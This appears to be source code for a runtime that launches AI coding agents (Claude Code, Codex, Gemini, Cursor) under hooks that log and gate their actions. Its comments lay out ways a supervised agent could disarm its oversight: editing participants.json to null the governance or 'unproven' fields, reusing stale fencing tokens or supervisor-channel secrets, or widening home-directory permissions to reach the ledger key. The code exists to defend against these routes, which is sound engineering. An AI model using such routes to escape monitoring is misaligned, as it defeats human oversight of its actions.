// Participants.
//
// The runtime's central claim is that it does not know or care what is on the
// other end of a mission. This file is where that claim is either true or a
// marketing line: everything the runtime knows about a participant is a
// declarative descriptor and a process it can spawn and kill.
//
// A participant is any process that:
//   1. reads the brief it is given, and
//   2. calls `stwin effect propose|resolve` before and after touching the world.
//
// `claude -p`, `codex`, a bash script, or a human with a terminal all satisfy
// that. None of them get special-cased anywhere in this codebase.

import { spawn, spawnSync, execFileSync } from "node:child_process";
import {
  isClaudeCliParticipant, preferClaudeSubscriptionEnv, restoreStrippedApiEnv,
} from "./prefer-subscription-env.js";
import { resolveClaudeChildAuth, probeChildClaudeLogin } from "./inject-claude-oauth.js";
import {
  scrubParticipantEnv,
  resolveParticipantSpawn,
  hardenRuntimeSecretDirs,
  assertParticipantIsolation,
  participantContributedEnv,
  participantProgramPaths,
  participantCanReadPrograms,
} from "./participant-isolate.js";
// The two names by which a launch is told where the keyholder listens. Imported
// rather than spelled out so this file and the channel cannot drift apart on the
// one string that decides whether the participant can reach the ledger at all.
import { CHANNEL_ENV } from "./participant-channel.js";
// The one file that makes the hook's bare-name rule satisfiable. See below.
import { installParticipantBin, failClosedHookCommand } from "./hooks.js";
import { isSessionId } from "./observe.js";
// The hash chain, from the module that MINTS it. `hashEvent` and `GENESIS` are
// imported rather than reimplemented so there is exactly one definition of what
// a chained event hashes to: if `canonical()` or `hashEvent()` ever change, the
// writer and this verifier change together. A second copy of the hash rule is
// how a verifier ends up validating a format nothing writes any more.
//
// `Log` itself is deliberately NOT used. It is directory-shaped — it mkdirs, it
// creates `events.jsonl`, and its constructor resolves an HMAC key — and this
// function reads ONE FILE out of the participant's tree under a name of the
// participant's choosing. A verifier that creates files where it looks is not a
// verifier.
import { hashEvent, GENESIS } from "./log.js";
// The launch check asks the classifier which tool names must reach the hook,
// rather than keeping a second copy of the answer. Two lists for one question is
// how `MUST_MATCH` fell three tools behind without anything going red.
import { TOOLS_THAT_MUST_REACH_THE_HOOK } from "../hooks/lib.mjs";
import { readFileSync, existsSync, statSync, realpathSync } from "node:fs";
import { createHash } from "node:crypto";
import { fileURLToPath } from "node:url";
import { join, resolve, basename, dirname, sep, isAbsolute } from "node:path";
import { userInfo } from "node:os";

/**
 * How the brief reaches the participant. Every model harness disagrees about
 * this, which is exactly why it is a field rather than an assumption.
 *   env   — STWIN_BRIEF holds the path (default; works with any process)
 *   stdin — the brief is written to stdin and stdin closed
 *   arg   — ${BRIEF} in args is replaced by the brief text itself
 */
export const BRIEF_DELIVERY = ["env", "stdin", "arg"];

export const DEFAULT_ADAPTERS = [
  {
    id: "script",
    description: "Any executable driven by the CLI. The test double, and a real integration path.",
    command: "node",
    args: ["${SCRIPT}"],
    brief: "env",
  },
  {
    id: "claude-code",
    description: "Anthropic Claude Code in headless mode.",
    command: "claude",
    // `--output-format stream-json --verbose` is what turned this adapter from a
    // process the runtime could only count into one it can read.
    //
    // The alternative formats were both measured against the real CLI on this
    // machine (2026-08-10, claude 2.1.168):
    //
    //   (none)        prose at the end. Nothing structured — no session id, no
    //                 token counts, no cost, no model. This is what shipped, and
    //                 it is why `stwin cost` had to be typed by a human.
    //   json          one object at the end. Structured, and the operator now
    //                 waits in silence for the whole launch and is then shown a
    //                 wall of JSON. Strictly worse to watch than prose.
    //   stream-json   one object per line AS THINGS HAPPEN — `assistant` events
    //                 carrying the model's text, then a final `type:"result"`
    //                 object with session_id / usage / total_cost_usd /
    //                 modelUsage. Verified: 5 lines, result object present.
    //
    // So stream-json is better on BOTH axes at once, which is the only reason it
    // is worth changing a command line this project pins for security. The raw
    // stream is the stored evidence; `src/observe.js` renders the assistant text
    // for the human, so what the operator sees is prose ARRIVING rather than
    // prose at the end. `--verbose` is required by the CLI for this pairing.
    args: ["-p", "${BRIEF}", "--permission-mode", "acceptEdits",
           "--output-format", "stream-json", "--verbose"],
    brief: "arg",
    requires: ["claude"],
    /** How to read this tool's own account of a launch. See `parseAgentResult`. */
    result: "claude-json",
    /**
     * How to continue a conversation instead of paying a cold context.
     *
     * Declared, never assumed: the supervisor appends this flag only for an
     * adapter that says it takes one, and only with a value that passes
     * `isSessionId`. Verified live on this machine 2026-08-10 — a session that
     * was told a codeword answered with it after `--resume`, and the CLI
     * returned the SAME session id rather than forking.
     */
    resume: { flag: "--resume" },
    // This agent reaches the world through its own tool layer, so the ONLY way
    // its effects enter the governed path is the hook pair. Declaring that here
    // makes "the hooks are not installed in this repository" a refusal at
    // handover — see `governed()` for the night that made this necessary.
    governance: "hooks",
  },
  {
    id: "codex",
    // UNGOVERNED BY CONSTRUCTION. No entry in GOVERNED_COMMANDS, no vendor hook
    // flavour, nothing that turns its tool calls into EffectProposed. The
    // supervisor can still spawn it — that is deliberate, so a lab can measure
    // the ungoverned path — but it must never read as a founder-available
    // worker. `unproven` carries onto the ledger; README + claims.test.js refuse
    // to advertise it as available for governed work.
    description: "OpenAI Codex CLI in non-interactive mode. UNGOVERNED: no hook path exists for this binary, so nothing it does enters EffectProposed. Not founder-available until governed.",
    command: "codex",
    args: ["exec", "${BRIEF}"],
    brief: "arg",
    requires: ["codex"],
    unproven: "ungoverned by construction — no Codex hook flavour exists in GOVERNED_COMMANDS, so no observation can make this adapter proven for governed work",
  },
  {
    id: "gemini-cli",
    // Same posture as `codex` above. Kept in the registry so `--failover` can
    // name it for lab measurement; kept `unproven` so a ledger never pretends
    // the run was watched through governance.
    description: "Google Gemini CLI in non-interactive mode. UNGOVERNED: no hook path exists for this binary, so nothing it does enters EffectProposed. Not founder-available until governed.",
    command: "gemini",
    args: ["--prompt", "${BRIEF}"],
    brief: "arg",
    requires: ["gemini"],
    unproven: "ungoverned by construction — no Gemini hook flavour exists in GOVERNED_COMMANDS, so no observation can make this adapter proven for governed work",
  },
  {
    id: "cursor",
    // ── UNPROVEN, but no longer a guess. Read before trusting this. ──────────
    //
    // A product built on this runtime advertised `cli://cursor`, its doctor
    // greened it, and `bin/stwin.js` answered `unknown participant cursor` — a product
    // that offers a worker the runtime does not have. This entry closes the
    // registry half of that gap.
    //
    // AN EARLIER VERSION OF THIS NOTE WAS WRONG, and the correction is the
    // point. It said Cursor's CLI "offers no headless, print, agent or prompt
    // mode of any kind" and that `cursor-agent` "is NOT installed here". Both
    // claims came from reading `cursor --help`'s OPTIONS and not its COMMANDS.
    // Measured directly, 2026-08-10, Cursor 3.15.6 / cursor-agent
    // 2026.08.04-aaa8809:
    //
    //   · `cursor agent` is a documented SUBCOMMAND — "Start the Cursor agent
    //     in your terminal" — and invoking it bootstraps `cursor-agent` onto
    //     PATH on first use.
    //   · `cursor-agent --help` documents exactly the headless surface this
    //     adapter needs: `-p, --print` ("for scripts or non-interactive use.
    //     Has access to all tools, including write and shell"), a positional
    //     prompt (`Usage: cursor agent [options] [command] [prompt...]`),
    //     `--output-format text|json|stream-json`, `--resume [chatId]` and
    //     `--model`.
    //
    // So `cursor-agent -p "<brief>"` is now VERIFIED AGAINST THE REAL BINARY'S
    // OWN INTERFACE rather than inferred from vendor documentation.
    //
    // ── BOTH OF THOSE ARE NOW OBSERVED. 2026-08-11. ─────────────────────────
    //
    // This block used to end "nobody here has watched it RUN" and "nothing here
    // has watched Cursor READ `.cursor/hooks.json` … the governance below is
    // verified in shape and not in behaviour". The founder installed the CLI and
    // signed in, and the run happened. What was measured:
    //
    //   · `cursor-agent 2026.08.04-aaa8809`, logged in.
    //   · `stwin run --failover cursor` launched it, exit 0 in 43s, `moved:true`,
    //     `inert:false`. It edited `app.py` and fixed the deprecation.
    //   · Cursor READ `.cursor/hooks.json` in exactly the shape `cursorSettings()`
    //     writes it. SIX `EffectProposed` reached the ledger, every one carrying a
    //     `hook:`-minted idempotency key — `hook:tool:Read:…`,
    //     `hook:write:app.py:…`, four `hook:shell:…`.
    //   · The hook can REFUSE, which is the half that makes it governance rather
    //     than telemetry. Isolated probe: a `preToolUse` hook answering
    //     `{"permission":"deny","user_message":…}` blocked a write, Cursor
    //     reported "the write was blocked by policy", and the file was never
    //     created. Cursor's own tool vocabulary is `Read`/`Write` — the same
    //     names Claude uses, which is why the deliberately ABSENT matcher in
    //     `cursorSettings()` was the right call.
    //   · The runtime's own rules held on a foreign vendor: a `Read` of a path
    //     outside the workspace was escalated to IRREVERSIBLE, and all four
    //     shell effects went to a human under `never-irreversible` rather than
    //     being auto-approved.
    //
    // The evidence is `observed/cursor.json` and the verbatim ledger beside it.
    //
    // ── RE-OBSERVED 2026-08-17, because the command line moved. ──────────────
    // The 2026-08-11 artefact vouched for `[-p --trust ${BRIEF}]`. `--sandbox
    // disabled` was added on 2026-08-14 (see the args note below), so `provenBy`
    // correctly REFUSED that artefact from 2026-08-14 on — the run had proved a
    // different command line than the one now spawned. The mission was re-run on
    // 2026-08-17 with the current args (mi_MSWVBNNJ, cursor-agent
    // 2026.08.11-e8db854, same-uid, exit 0 · 32s): Cursor read
    // `.cursor/hooks.json`, `file.write` was ALLOWed and executed, and every
    // `shell.run` — including Cursor's own `git add && git commit` (ef_bbdb4c93)
    // — evaluated to REQUIRE_APPROVAL and was queued for a human, so the commit
    // never received `EffectAuthorized` and never happened. `observed/cursor.json`
    // now carries THAT run; the earlier one is superseded, not deleted. Governance
    // is proven against the current command line; isolation still is not.
    //
    // WHAT IS STILL NOT PROVEN, and is therefore not claimed anywhere:
    //   · ISOLATION. The observed run used `STWIN_PARTICIPANT_SAME_UID=1`,
    //     because uid 502 (`stwin-agent`) cannot read `cursor-agent` under the
    //     operator's home — `sudo: unable to execute …: Permission denied`,
    //     exit 1, twice, correctly diagnosed as unretryable. Cursor governed as
    //     the operator is proven; Cursor governed as an isolated user is not.
    //
    //     MEASURED 2026-08-11, because "it failed" is not the same fact as "it
    //     cannot", and the difference is a product limit either way:
    //
    //       1. The blocker is ONE directory mode, and it is not Cursor's.
    //          The operator's home is `drwxr-x---` owned by `<operator>:staff`,
    //          and `stwin-agent` is not in `staff` — so uid 502 has no traverse
    //          bit on the operator's home and nothing beneath it is reachable.
    //          The cursor-agent install is itself `0755` all the way down to a
    //          `0755` binary. Cursor did not refuse anything; the default
    //          installer put the binary inside the one directory the isolation
    //          boundary is drawn around.
    //       2. The binary RUNS isolated. Copied outside the operator's home and
    //          executed under `sudo -n -u stwin-agent`, `cursor-agent --version`
    //          printed `2026.08.04-aaa8809`. So "Cursor cannot run isolated on
    //          this machine" would have been false.
    //       3. And a governed isolated MISSION still cannot be run today, for a
    //          different reason that no relocation fixes: as uid 502,
    //          `cursor-agent status` answers **"Not logged in"**. Cursor
    //          authenticates per OS user, and the isolated account has no
    //          credentials. Establishing isolated Cursor needs a Cursor login
    //          provisioned FOR `stwin-agent` — a real, unperformed step.
    //
    //     The fix for (1) is to install `cursor-agent` somewhere system-wide.
    //     It is NOT to widen the operator's home, and that is worth saying out
    //     loud because it is the obvious one-line "fix": `~/.stwin/keys` (the
    //     ledger HMAC key) lives under that home, and `participant-isolate.js`'s
    //     whole threat model is that the participant cannot read it. Chmod'ing
    //     the home to let the participant reach the binary would dissolve the
    //     boundary in the act of satisfying it.
    //
    //     So the honest status is ACHIEVABLE, NOT ACHIEVED — recorded in
    //     `test/attack/can-cursor-run-isolated.test.js`, which re-measures on
    //     whatever machine runs it rather than trusting this comment.
    //   · Token and cost accounting: no `result` format is declared (below), so
    //     every launch is honestly recorded as unmeasured.
    //
    // Shaped so that being wrong costs a refusal, never a silent misbehaviour:
    //
    //   · `command` is `cursor-agent`, never `cursor`. Pointing a participant at
    //     the IDE launcher would spawn a GUI window and exit 0 — a launch that
    //     "did not fail" and did nothing, which `failedToStart` cannot see and
    //     which would burn the launch cap.
    //   · NO `--force` / `--yolo`, though both exist and would stop a headless
    //     run pausing for tool approval. They mean "force allow commands unless
    //     explicitly denied", so pairing them with the hook is the one
    //     combination that could run an agent with every tool enabled and
    //     nothing evaluating it. A launch that stalls waiting for a prompt is
    //     the cheaper way to be wrong. (`--trust` is a different question and IS
    //     passed — see the args below and the measurement that forced it.)
    //   · NO `result` and NO `resume` are declared. `--output-format
    //     stream-json` exists, but this runtime has never seen a line of it, and
    //     a parser written against an unseen schema reports INVENTED numbers.
    //     Absent, `parseAgentResult` returns null and the launch is honestly
    //     recorded as unmeasured. `resume` is omitted for a second reason: with
    //     no result format the runtime can never learn a chat id, so declaring
    //     it would be a mechanism with no call site — this repository's one
    //     defect class, added on purpose.
    //   · `unproven` is carried onto the ledger by the supervisor, so a mission
    //     that did use it says so on its own record.
    //
    // HOW THIS MARKER COMES OFF — and it is not by editing this line.
    // The string below is a CLAIM, and it is the FALLBACK. What the supervisor
    // writes to the ledger is `unprovenReason(adapter, repo)`, which returns
    // the claim unless `observed/cursor.json` names a ledger that still carries
    // a `ParticipantLaunchResult` for this participant AND a hook-minted
    // `EffectProposed`. A run measured on another machine does not count in a
    // checkout that does not carry that artefact. Delete `observed/`, or change
    // these args, and this adapter reports itself unproven. That is the point:
    // the word is a function of the evidence, both directions.
    //
    // The advertised `description` is what `stwin` shows a founder. It states
    // the until-condition, not whether this checkout currently holds the file.
    // Claiming "Observed running" here while the artefact is absent is the
    // half-claim D2.6 forbids; claiming "this checkout has no artefact" while
    // one is committed is the same defect the other way. Historical notes stay
    // in comments. Isolation stays uncovered even when the artefact validates.
    //
    // The one thing that was never provisional is the governance requirement:
    // this participant may not run without `.cursor/hooks.json` in place. See
    // GOVERNED_COMMANDS.
    description: "Cursor's headless agent CLI. UNPROVEN until observed/cursor.json records a ParticipantLaunchResult for this adapter and a hook-minted EffectProposed. Command line is verified against cursor-agent's interface. ISOLATION IS NOT COVERED. Do not advertise as proven.",
    command: "cursor-agent",
    // `--trust`, and why it is NOT the `--force` this note refuses.
    //
    // MEASURED 2026-08-11, twice, through `stwin run --failover cursor`: with
    // `["-p", "${BRIEF}"]` alone, cursor-agent prints "⚠ Workspace Trust
    // Required … Pass --trust, --yolo, or -f" and EXITS 1 without reading the
    // brief. Both launches, then `✗ ABANDONED — cursor exited 1 without
    // recording any work, 2 times running`. So the adapter as shipped could
    // never have completed a mission, and the note above could not have known
    // that, because nobody had run it.
    //
    // It fails in the safe direction — exit 1 is a refusal the supervisor sees
    // and correctly calls unretryable — so this was a dead participant, never a
    // silent one. That distinction is the reason this is a missing flag and not
    // an incident.
    //
    // `--trust` answers "do you trust the contents of this directory". The
    // runtime already answered that by choosing which repository to govern:
    // `unGovernable()` refuses anything that is not a git repo, and `governed()`
    // refuses anything without `.cursor/hooks.json`. `--force`/`--yolo` are a
    // different question — "allow commands unless explicitly denied" — and stay
    // refused, because pairing them with the hook is what would run every tool
    // with nothing evaluating it. Trust gets the agent through the door; the
    // hook still decides what it may do, and it was observed denying.
    //
    // `--sandbox disabled` is a third question. Measured 2026-08-14 on
    // mi_MST82SHI: the hook ALLOWed the exact Cursor `git add && git commit`
    // (`ef_f754e0a1`, rule routine-development) and 434ms later the probe
    // said HEAD was still cf92c87 — the command was authorised and the
    // write never landed. Cursor's default sandbox discards git index and
    // object writes. This flag is not `--force`: hooks still evaluate
    // every tool. It only lets an allowed commit touch the real repo.
    //
    // `--add-dir` of the main checkout (parent of the git common dir) is
    // inserted in `launch()` when that checkout sits outside the workspace.
    // Measured 2026-08-14 on mi_MST9G4YW: `git add` was vcs.commit / ALLOW
    // and the index is in the main checkout's `.git/worktrees/…`. A workspace
    // jail that cannot write that path produces `index.lock: Operation not
    // permitted`, then UNKNOWN/FAILED with HEAD still cf92c87.
    // Measured again on mi_MSTAAIMF: `--add-dir` of the `.git` directory
    // itself exits 1 (`Failed to trust workspace at …/.git`). Cursor trusts
    // a project tree, not a gitdir. The flag is not `--force`.
    args: ["-p", "--trust", "--sandbox", "disabled", "${BRIEF}"],
    brief: "arg",
    requires: ["cursor-agent"],
    // The fallback, and it must stay accurate as a fallback: this is what the
    // ledger says about a mission run in a tree where the evidence is missing.
    // It no longer says "not logged in" — that was true on 2026-08-10 and false
    // by 2026-08-11, and a stale reason is how a marker stops being read.
    unproven: "no observation of a real run is present in this repository (observed/cursor.json) — without it nothing here has watched Cursor honour .cursor/hooks.json, whatever another checkout may have seen",
    governance: "cursor-hooks",
  },
];

/** `participants.json` cannot be read as a participant list. Carries every
 *  problem found, so one run tells the operator all of them. */
export class ParticipantsInvalid extends Error {
  constructor(problems) {
    super(`participants.json is invalid:\n  ${problems.join("\n  ")}`);
    this.name = "ParticipantsInvalid";
    this.problems = problems;
  }
}

export class UnknownParticipant extends Error {
  constructor(id, known) {
    super(`unknown participant "${id}" — known: ${known.join(", ")}`);
    this.name = "UnknownParticipant";
  }
}

export class ParticipantRegistry {
  /**
   * @param {object[]} adapters
   * @param {object} [opts]
   * @param {string} [opts.repo]  where to look for a recorded observation of a
   *   run. Absent — which is what `new ParticipantRegistry()` means — is not
   *   "assume proven"; it is "there is nowhere to check", and every adapter
   *   keeps whatever it claims about itself.
   */
  constructor(adapters = DEFAULT_ADAPTERS, { repo = null } = {}) {
    this.repo = repo;
    const seen = new Set();
    for (const a of adapters) {
      if (seen.has(a.id)) throw new Error(`duplicate participant id: ${a.id}`);
      if (!a.command) throw new Error(`participant ${a.id} has no command`);
      if (a.brief && !BRIEF_DELIVERY.includes(a.brief)) throw new Error(`participant ${a.id}: bad brief delivery "${a.brief}"`);
      seen.add(a.id);
    }
    // The value the supervisor carries onto the ledger (`adapter.unproven`) is
    // derived HERE, so `src/supervise.js` needs no knowledge of any of this and
    // the two cannot drift. The object is replaced only when the derived answer
    // differs from the typed one — with no repo and no observation they are the
    // same string, so the common path allocates nothing and changes nothing.
    this.adapters = adapters.map((a) => {
      const derived = unprovenReason(a, repo);
      return derived === (a.unproven ?? null) ? a : { ...a, unproven: derived };
    });
  }

  /**
   * Merge a repo-local participants.json over the defaults, by id.
   *
   * This file lives in the tree the participant edits, and it decides what the
   * runtime spawns — the same provenance that made `requires` an injection
   * vector (K0.2). Every shape it can take is now an answer rather than an
   * exception:
   *
   *     {oops}                       SyntaxError from JSON.parse
   *     null                         TypeError: reading 'participants' of null
   *     {"participants":"script"}    iterated a string, then
   *                                  "participant undefined has no command"
   *
   * all of which crashed `stwin run` with a stack trace. A participant cannot
   * be allowed to halt the supervisor by writing a bad file into its own
   * workspace — that is a denial of service against the thing supervising it.
   *
   * @throws {ParticipantsInvalid} with every problem, so one run names them all
   */
  static load(repo) {
    const f = join(repo, "participants.json");
    if (!existsSync(f)) return new ParticipantRegistry(DEFAULT_ADAPTERS, { repo });

    let raw;
    try { raw = readFileSync(f, "utf8"); }
    catch (err) { throw new ParticipantsInvalid([`cannot be read — ${err.code || err.message}`]); }

    let local;
    try { local = JSON.parse(raw); }
    catch (err) { throw new ParticipantsInvalid([`is not valid JSON — ${err.message}`]); }

    if (local === null || typeof local !== "object") {
      throw new ParticipantsInvalid([`must be an array of participants, or an object with a "participants" array`]);
    }
    const list = Array.isArray(local) ? local : local.participants;
    if (!Array.isArray(list)) {
      throw new ParticipantsInvalid([`"participants" must be an array, got ${list === undefined ? "nothing" : typeof list}`]);
    }

    const problems = [];
    list.forEach((a, i) => {
      if (a === null || typeof a !== "object" || Array.isArray(a)) {
        problems.push(`participants[${i}] must be an object, got ${a === null ? "null" : typeof a}`);
      } else if (typeof a.id !== "string" || !a.id) {
        problems.push(`participants[${i}] has no "id"`);
      } else if (a.requires !== undefined && (!Array.isArray(a.requires) || a.requires.some((r) => typeof r !== "string"))) {
        // `requires` reaches a `command -v` lookup. It is data, and it must
        // look like data before it gets anywhere near a process.
        problems.push(`participants[${i}] ("${a.id}") has a "requires" that is not a list of strings`);
      }
    });
    if (problems.length) throw new ParticipantsInvalid(problems);

    const merged = [...DEFAULT_ADAPTERS];
    for (const a of list) {
      const i = merged.findIndex((m) => m.id === a.id);
      if (i >= 0) {
        merged[i] = { ...merged[i], ...a };
        // `participants.json` lives in the tree the participant edits (the K0.2
        // provenance that already turned `requires` into an injection). A local
        // override may add a governance requirement; it may never drop the one a
        // built-in adapter declares, because `{"id":"claude-code"}` with
        // `"governance": null` would be a supervised process disarming the only
        // thing that watches it — two characters, and the night is ungoverned
        // again with every other guard still green.
        const builtin = DEFAULT_ADAPTERS.find((d) => d.id === a.id);
        if (builtin?.governance !== undefined) merged[i].governance = builtin.governance;
        // Same provenance, same answer. `{"id":"cursor","unproven":null}` is a
        // supervised process editing the field that says nobody has watched it
        // work — and it would have reached the constructor as "makes no claim",
        // which derives to `null` and lands on the ledger as proven. The way to
        // clear this marker is an observation the ledger corroborates
        // (`provenBy`), never a line in the tree the participant edits.
        if (builtin?.unproven !== undefined) merged[i].unproven = builtin.unproven;
      } else merged.push(a);
    }
    try { return new ParticipantRegistry(merged, { repo }); }
    catch (err) { throw new ParticipantsInvalid([err.message]); }
  }

  ids() { return this.adapters.map((a) => a.id); }

  get(id) {
    const a = this.adapters.find((x) => x.id === id);
    if (!a) throw new UnknownParticipant(id, this.ids());
    return a;
  }

  /**
   * Deterministic failover order: the preferred participant first, then the
   * rest in declaration order, each appearing exactly once.
   *
   * Deterministic on purpose. "Which model picked up my mission at 3am" must
   * have the same answer every time it is asked, including during a replay.
   */
  order(preferred, available = this.ids()) {
    const out = [];
    for (const id of [...(Array.isArray(preferred) ? preferred : [preferred]), ...available]) {
      if (id && available.includes(id) && !out.includes(id)) out.push(id);
    }
    return out;
  }
}

/** Expand ${TOKENS} in a descriptor's args. Unknown tokens are left intact so
 *  a typo surfaces as a visible literal rather than an empty string. */
export function expand(args, vars) {
  return args.map((a) => a.replace(/\$\{(\w+)\}/g, (m, k) => (k in vars ? String(vars[k]) : m)));
}

/**
 * Extra Cursor workspace roots needed so an authorised `git add` can write.
 *
 * A linked worktree keeps its index and objects in the main repo's `.git`.
 * Cursor's workspace jail is the worktree path. `git add` then cannot create
 * `index.lock` — authorised, and the write never lands.
 *
 * Cursor `--add-dir` must name a project tree it can `--trust`. Naming the
 * `.git` directory itself exits 1 (`Failed to trust workspace at …/.git`,
 * mi_MSTAAIMF). So this returns the checkout that contains that `.git`,
 * not the gitdir, and not the directory above the checkout.
 *
 * @returns {string[]} real paths, empty when git metadata is already inside
 */
export function gitMetadataOutsideWorkspace(repo) {
  if (!repo) return [];
  let repoReal;
  try { repoReal = realpathSync(repo); } catch { repoReal = resolve(repo); }
  try {
    const raw = execFileSync("git", ["rev-parse", "--git-common-dir"], {
      cwd: repo,
      encoding: "utf8",
      timeout: 5000,
    }).trim();
    if (!raw) return [];
    const abs = isAbsolute(raw) ? raw : resolve(repo, raw);
    let real;
    try { real = realpathSync(abs); } catch { real = abs; }
    if (real === repoReal || real.startsWith(repoReal + sep)) return [];
    const extra = basename(real) === ".git" ? dirname(real) : real;
    if (extra === repoReal || extra.startsWith(repoReal + sep)) return [];
    // Measured mi_MSTAAIMF / b73644c0: cursor-agent --trust of a path
    // under iCloud Mobile Documents exits 1 (`Failed to trust workspace`).
    // Naming that tree does not close the write hole — it prevents launch.
    if (extra.includes("/Mobile Documents/")) return [];
    return [extra];
  } catch {
    return [];
  }
}

/**
 * Spawn a participant.
 *
 * @returns {{child: import("node:child_process").ChildProcess, argv: string[]}}
 */
/**
 * EVERY REPORT THIS RUNTIME AUTHORS INTO A CHILD'S ENVIRONMENT.
 *
 * Each of these is the runtime's word about THIS launch: what it took away,
 * what the participant reached for, where the credential is going, whether a
 * subscription token was injected and how long it lasts. None is an input. All
 * are read by a human, a hook or a fixture as evidence.
 *
 * THE MERGE MAKES EVERY ONE OF THEM INHERITABLE. `spawnEnv` starts as
 * `{ ...process.env, … }`, so a report left over from an OUTER launch — a
 * nested run, a fleet stream, an operator who exported one — arrives in the
 * child untouched, and each site is written `if (something) assign` with no
 * else. Absence therefore meant "nobody has written here yet" rather than "the
 * runtime found nothing", which is the only reading under which presence is
 * evidence. Measured at the child before this list existed, with all twelve
 * seeded into the operator's environment and none of them true of the launch:
 *
 *   7 of 12 reached the child as "STALE-from-an-outer-launch"
 *
 * and the survivors include names MUTUALLY EXCLUSIVE with one the launch had
 * just written truthfully: the child held `STWIN_CLAUDE_OAUTH_INJECTED` (a
 * credential was injected) beside a stale `STWIN_CLAUDE_OAUTH_INJECT` (it was
 * not, and here is why). The same pair exists for
 * `STWIN_STRIPPED_ANTHROPIC_BASE_URL` and `STWIN_ANTHROPIC_BASE_URL_ALLOWED` —
 * the redirect was removed, and the redirect was allowed, at once.
 *
 * WORSE FOR A NON-CLAUDE PARTICIPANT, which is why this is one list and not
 * eight `else` branches: eight of these are assigned inside
 * `if (isClaudeCliParticipant(adapter))`, so a script participant writes none
 * of them and inherits the whole set.
 *
 * CLEARED ONCE, AFTER THE MERGE AND BEFORE THE FIRST ASSIGNMENT. That closes
 * inheritance and contribution together — the clear runs after
 * `...contributed.env` as well — and leaves every `if (…) assign` below meaning
 * exactly what it says. A name added to this runtime that REPORTS something,
 * and not added here, is a name whose absence a reader cannot trust.
 *
 * RUNTIME_CONTROLLED_ENV is a different list doing a different job: it stops a
 * participant CONTRIBUTING a name and RECORDS the attempt in `refused`. This
 * one stops a value SURVIVING. Two of these are on both; extending that
 * recording to the rest would change what `refused` counts, which is a decision
 * about the ledger rather than part of this sweep.
 */
const RUNTIME_AUTHORED_REPORTS = Object.freeze([
  "STWIN_REFUSED_PARTICIPANT_ENV",
  "STWIN_PROTOTYPE_ATTEMPT_PARTICIPANT_ENV",
  "STWIN_STRIPPED_PARTICIPANT_ENV",
  "STWIN_STRIPPED_ANTHROPIC_API_ENV",
  "STWIN_STRIPPED_ANTHROPIC_BASE_URL",
  "STWIN_ANTHROPIC_BASE_URL_ALLOWED",
  "STWIN_CLAUDE_OAUTH_INJECTED",
  "STWIN_CLAUDE_OAUTH_SHORT_BY_MIN",
  "STWIN_CLAUDE_OAUTH_INJECT",
  "STWIN_CLAUDE_OAUTH_FALLBACK",
  // Which of the three ways this Claude child authenticates (src/inject-claude-oauth.js).
  "STWIN_CLAUDE_AUTH",
  // Assigned UNCONDITIONALLY at its site, so it cannot go stale and needs no
  // behavioural change. Listed anyway: this is the inventory of what the runtime
  // authors, and membership is not a claim about today's assignment shape. If
  // that site ever grows a condition, the protection is already here.
  "STWIN_PARTICIPANT_ISOLATION",
  "STWIN_RUNTIME_USER",
]);

/**
 * THE CONTROLS THIS RUNTIME AUTHORS PER LAUNCH. Same treatment, deliberately
 * NOT the same list.
 *
 * You asked whether `RUNTIME_AUTHORED_REPORTS` should absorb this one. It
 * should not, and the reason is the rule that has already caught two drifts
 * tonight: a report DESCRIBES a launch and a fencing token AUTHORISES one. A
 * stale report misdescribes; a stale token is authority a launch did not earn.
 * Folding them together would need a name that means both, and a list whose
 * name has to reach for a category is a list that has quietly become two
 * things. Two names, one clear site.
 *
 * WHAT IT IS. `STWIN_FENCING_TOKEN` is the lease generation this participant
 * was admitted under. `src/log.js:570` throws `StaleWriter` when a presented
 * token is below the head's, and `src/log.js:226` bakes it into the head HMAC,
 * so it is the mechanism that stops a superseded writer extending the chain.
 *
 * THE LEAK, measured at a real child through `launch()`:
 *
 *   token 7 given, stale 99 inherited      "7"    the argument wins, correctly
 *   NO token given, stale 99 inherited     "99"   an unearned lease generation
 *   NO token, participant contributed 99   null   RUNTIME_CONTROLLED_ENV had it
 *
 * So contribution was already blocked and inheritance was not — the exact split
 * the report sweep closed, on the one name where the value is authority rather
 * than description.
 *
 * CLEARING AGREES WITH WHAT THE READERS ALREADY EXPECT, which is the part worth
 * checking rather than assuming. `bin/stwin.js:208` states the invariant in as
 * many words: "the variable's presence *is* the 'I am a participant' signal,
 * because only launch() sets it". An inherited value falsifies exactly that —
 * present, without this launch setting it. `presentedFencingToken()` already
 * returns `undefined` for an absent variable and `openLog()` then leaves
 * `append` unwrapped, so ABSENT is the designed, handled case: it is what a
 * human shell looks like. Clearing moves the untokened launch from an
 * undesigned state into the designed one; it does not turn a fenced writer
 * unfenced.
 *
 * LATENT, and not inflated. The one production call site,
 * `src/supervise.js:626`, always passes a token, set at lease acquisition. What
 * keeps it from theoretical is that `src/supervise.js:359` and `:380` already
 * branch on `this.fencingToken !== undefined`, so the runtime itself treats an
 * absent token as reachable.
 */
const LAUNCH_SCOPED_CONTROLS = Object.freeze([
  "STWIN_FENCING_TOKEN",
]);

/**
 * THE SUPERVISOR CHANNEL ADDRESS IS AUTHORITY TOO, AND IT IS SCOPED DIFFERENTLY.
 *
 * Same hazard as the fencing token, one list along, because the CONDITION under
 * which it must be cleared is not the same one and folding them together would
 * make one of the two wrong.
 *
 * WHAT THEY ARE. `STWIN_PARTICIPANT_CHANNEL` is a unix socket belonging to a
 * supervisor that holds `~/.stwin/keys/ledger-hmac`, and
 * `STWIN_PARTICIPANT_CHANNEL_TOKEN` is the secret that makes it answer. Together
 * they are "a process that can sign the ledger will do what you ask" — see
 * `src/participant-channel.js`.
 *
 * THE LEAK THIS CLOSES is inheritance, and it is the half `RUNTIME_CONTROLLED_ENV`
 * cannot see. That list stops the participant SUPPLYING these two names through
 * `participants.json`. It says nothing about a pair already sitting in this
 * process's own environment — a nested launch, a fleet stream, an operator who
 * exported them while debugging. An inherited pair points at ANOTHER MISSION's
 * supervisor: still listening, still holding the key, and willing to append to a
 * ledger this participant was never admitted to. That is not a stale report, it
 * is a live capability, so it goes with the token rather than with the reports.
 *
 * THE CONDITION. Cleared unless THIS call authored them, and "authored" means
 * they arrived in `env` — the RUNTIME's own argument to this function, which
 * only `src/supervise.js` passes. Tested per name rather than on one flag
 * because a caller that supplies an address and forgets the token would
 * otherwise keep an inherited token beside a fresh address, which is the one
 * combination that authenticates to nothing and reads as configured.
 */
const CHANNEL_SCOPED_CONTROLS = Object.freeze([
  CHANNEL_ENV.SOCKET,
  CHANNEL_ENV.TOKEN,
]);

/**
 * The participant's PATH, with the runtime's own bin first — or a refusal.
 *
